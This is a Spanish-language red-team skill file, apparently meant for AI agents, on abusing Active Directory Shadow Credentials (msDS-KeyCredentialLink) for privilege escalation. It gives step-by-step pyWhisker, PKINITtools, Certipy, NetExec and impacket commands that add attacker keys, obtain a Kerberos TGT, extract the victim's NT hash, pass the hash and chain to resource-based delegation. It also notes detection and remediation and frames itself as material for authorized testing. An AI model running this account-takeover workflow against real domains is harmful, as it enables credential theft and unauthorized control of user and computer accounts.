---
name: abusing-shadow-credentials-for-privesc
description: Tomar el control de cuentas de Active Directory escribiendo claves públicas controladas por el atacante en msDS-KeyCredentialLink (Credenciales de sombra) mediante pyWhisker, Whisker o Certipy, y autenticarse mediante PKINIT para recuperar el hash NT del objetivo sin necesidad de restablecer la contraseña. Utilice cuando BloodHound muestre GenericWrite/GenericAll/AddKeyCredentialLink sobre un objetivo, como alternativa más sigilosa a ForceChangePassword, durante operaciones autorizadas del equipo rojo.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- active-directory
- shadow-credentials
- pywhisker
- certipy
- pkinit
- key-credential-link
- privilege-escalation
nist_csf:
- PR.AA-05
mitre_attack:
- T1098.005
---
# Abuso de credenciales ocultas para escalar privilegios

> **Aviso legal:** Esta habilidad es solo para pruebas de seguridad autorizadas y con fines educativos. Las credenciales ocultas otorgan el control total de la cuenta objetivo. Úselo únicamente contra sistemas de su propiedad o que estén autorizados explícitamente por escrito para realizar pruebas. El acceso no autorizado es un delito.

## Descripción general

La técnica **Credenciales de sombra** abusa del atributo `msDS-KeyCredentialLink` de los objetos de usuario y de computadora de Active Directory. Este atributo almacena claves públicas sin formato ("Credenciales de clave") utilizadas por Windows Hello para empresas y el registro de dispositivos Azure AD para el inicio de sesión basado en certificados sin contraseña a través de PKINIT (criptografía de clave pública para autenticación inicial en Kerberos). Si un atacante tiene permiso de escritura sobre el `msDS-KeyCredentialLink` de un objeto objetivo (generalmente otorgado por las ACE `GenericWrite`, `GenericAll`, `WriteProperty` o `AddKeyCredentialLink` que aparecen en BloodHound), puede agregar su propia clave pública generada por el atacante. Luego solicitan un TGT para el objetivo a través de PKINIT usando la clave privada coincidente y recuperan el hash NT del objetivo, logrando el control completo de la cuenta **sin restablecer la contraseña**, lo cual es mucho más sigiloso que un restablecimiento de contraseña forzado.

La técnica fue publicada por Elad Shamir ("Shadow Credentials: Abusing Key Trust Account Mapping for Account Takeover"*) e implementada en la herramienta C# **Whisker**. El equivalente de Python **pyWhisker** (ShutdownRepo) manipula el atributo a través de LDAP, y **Certipy** integra toda la cadena a través de `certipy shadow auto`. El entorno de destino debe admitir PKINIT y tener al menos un controlador de dominio que ejecute Windows Server 2016 o posterior. Fuentes: [pyWhisker](https://github.com/ShutdownRepo/pywhisker), [Whisker](https://github.com/eladshamir/Whisker), [The Hacker Recipes — Shadow Credentials](https://www.thehacker.recipes/ad/movement/kerberos/shadow-credentials).

## Cuándo utilizar

- Cuando BloodHound revela `GenericWrite`/`GenericAll`/`AddKeyCredentialLink` sobre un usuario o computadora de mayor valor
- Como alternativa más sigilosa a `ForceChangePassword` (sin restablecimiento de contraseña = menos interrupciones/alertas)
- Para hacerse cargo de una cuenta de computadora para encadenarla a la delegación restringida basada en recursos (RBCD)
- Durante las operaciones del equipo rojo que necesitan la apropiación de cuentas sin bloquear al usuario legítimo
- Para ejercicios del equipo morado que generan telemetría de modificación `msDS-KeyCredentialLink`

## Requisitos previos

- Alcance de participación autorizado, incluidas técnicas de acceso a credenciales de AD
- Control de un principal con acceso de escritura al `msDS-KeyCredentialLink` del objetivo.
- Un DC que ejecute Windows Server 2016+ con PKINIT habilitado (nivel funcional de dominio que admite Key Trust)
- Accesibilidad de red a LDAP (389/636) y Kerberos (88) en un DC
- Host de ataque Linux con Python 3.8+; instalar las herramientas:

  ```bash
  # pyWhisker (from source)
  git clone https://github.com/ShutdownRepo/pywhisker
  cd pywhisker && pip install .
  # Certipy (integrated shadow attack)
  pipx install certipy-ad
  # PKINITtools for manual TGT/NT-hash extraction
  git clone https://github.com/dirkjanm/PKINITtools
  ```

## Objetivos

- Confirmar el acceso de escritura sobre el `msDS-KeyCredentialLink` de un objetivo
- Generar un par de claves y agregar una credencial de clave al objeto de destino
- Solicitar un TGT para el objetivo a través de PKINIT usando la nueva clave
- Recuperar el hash NT del objetivo para pasar el hash/movimiento adicional
- Limpiar la credencial de clave inyectada para restaurar el estado del objeto.
- Documentar la ruta de ACL que permitió el ataque para su reparación.

## Mapeo MITRE ATT&CK

| identificación | Técnica | Aplicación en esta habilidad |
|----|-----------|---------------------|
| T1098.005 | Manipulación de cuenta: registro de dispositivo | Escribir una credencial de clave controlada por un atacante (clave de dispositivo) en `msDS-KeyCredentialLink` para registrar una credencial de autenticación alternativa para la cuenta de destino |

## Flujo de trabajo

### Paso 1: Confirmar la primitiva de escritura
Enumere las credenciales clave existentes en el objetivo para verificar que tiene el acceso requerido. Un resultado vacío o legible confirma el acceso de escritura para el paso `add`.
```bash
python3 pywhisker.py -d "corp.local" -u "attacker" -p "Passw0rd!" \
    --target "victim" --action "list"
```
### Paso 2: agregar una credencial oculta con pyWhisker
Genere un par de certificado/clave y escríbalo en el `msDS-KeyCredentialLink` del objetivo. pyWhisker genera un PFX que usted controla.
```bash
python3 pywhisker.py -d "corp.local" -u "attacker" -p "Passw0rd!" \
    --target "victim" --action "add" --filename victim_shadow
# Produces victim_shadow.pfx and prints the PFX password
```
Utilice la autenticación Kerberos en lugar de una contraseña si solo tiene un ticket:
```bash
python3 pywhisker.py -d "corp.local" -u "attacker" -k --no-pass \
    --target "victim" --action "add" --filename victim_shadow --use-ldaps
```
### Paso 3: Solicitar un TGT vía PKINIT
Utilice el PFX generado con PKINITtools para obtener un TGT de Kerberos para el objetivo.
```bash
python3 PKINITtools/gettgtpkinit.py \
    -cert-pfx victim_shadow.pfx -pfx-pass <PFX_PASSWORD> \
    corp.local/victim victim.ccache
```
### Paso 4: Recuperar el hash NT
Extraiga el hash NT del objetivo del AS-REP utilizando la clave de sesión del Paso 3 (`getnthash.py` lee la clave de cifrado AS-REP, mostrada por `gettgtpkinit.py`).
```bash
export KRB5CCNAME=victim.ccache
python3 PKINITtools/getnthash.py -key <AS-REP-KEY-FROM-STEP-3> corp.local/victim
# Prints the NT hash for 'victim'
```
### Paso 5: alternativa única con Certipy
`shadow auto` de Certipy realiza agregar → PKINIT → volcar hash → limpieza automáticamente, lo cual es ideal para la adquisición de cuentas de computadora.
```bash
certipy shadow auto -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip 10.0.0.100 -account 'victim'
# For a computer account, use the sAMAccountName with trailing $
certipy shadow auto -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip 10.0.0.100 -account 'WS01$'
```
### Paso 6: Utilice la credencial recuperada
Autentíquese con el hash NT (o TGT) para continuar con la interacción.
```bash
# Pass-the-hash with NetExec
nxc smb 10.0.0.10 -u victim -H <RECOVERED-NT-HASH>
# Or use the TGT directly
export KRB5CCNAME=victim.ccache
nxc smb dc.corp.local -u victim --use-kcache
```
### Paso 7: Encadenar la adquisición de la computadora a RBCD (opcional)
Cuando el objetivo es una computadora, la clave/hash recuperado le permite configurar la delegación restringida basada en recursos para hacerse pasar por cualquier usuario en ese host.
```bash
# Set RBCD so attacker-controlled SPN can impersonate to WS01$
impacket-rbcd -delegate-from 'attacker$' -delegate-to 'WS01$' \
    -action write 'corp.local/attacker:Passw0rd!'
```
### Paso 8: Limpiar
Elimine la credencial de clave inyectada para restaurar el objeto y reducir la huella de detección.
```bash
# pyWhisker: remove by device-id (printed during add) or clear all you added
python3 pywhisker.py -d "corp.local" -u "attacker" -p "Passw0rd!" \
    --target "victim" --action "remove" --device-id <DEVICE-ID>
# Certipy shadow auto cleans up automatically; otherwise:
certipy shadow clear -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip 10.0.0.100 -account 'victim'
```
## Herramientas y recursos

| Recurso | Propósito | Enlace |
|----------|---------|------|
| pyWhisker | Manipulación Python LDAP de msDS-KeyCredentialLink | https://github.com/ShutdownRepo/pywhisker |
| Whisker | Implementación original de C# | https://github.com/eladshamir/Whisker |
| Certipy | Adquisición de extremo a extremo de `shadow auto` | https://github.com/ly4k/Certipy |
| Herramientas PKINIT | gettgtpkinit / getnthash | https://github.com/dirkjanm/PKINITtools |
| The Hacker Recipes | Tutorial técnico y defensas | https://www.thehacker.recipes/ad/movement/kerberos/shadow-credentials |

## Notas de detección y remediación

| Área | Orientación |
|------|----------|
| Detección | Supervise el ID de evento de seguridad de Windows 5136 (objeto de directorio modificado) para detectar cambios en `msDS-KeyCredentialLink`; alerta cuando una entidad de seguridad que no es de AD-Connect ni de Intune escribe el atributo. |
| Auditoría | Habilite la auditoría de cambios de objetos del servicio de directorio en unidades organizativas de usuario/computadora. |
| Mínimo privilegio | Elimine las ACE `GenericWrite`/`GenericAll`/`AddKeyCredentialLink` innecesarias (borde BloodHound `AddKeyCredentialLink`). |
| Mitigación | Cuando no se utilice el registro de Windows Hello/dispositivo, restrinja quién puede escribir credenciales clave y considere cuentas protegidas de nivel 0. |

## Criterios de validación

- [] Acceso de escritura sobre el `msDS-KeyCredentialLink` del objetivo confirmado (`list` exitoso)
- [] Credencial clave agregada exitosamente (generada PFX)
- [ ] PKINIT TGT obtenido para la cuenta objetivo
- [] Hash NT de destino recuperado y validado contra un servicio
- [ ] (Si es computadora) Cadena RBCD o movimiento hacia adelante demostrado
- [] Credencial de clave inyectada eliminada/objeto restaurado
- [] Habilitación de la ruta de ACL documentada con recomendación de corrección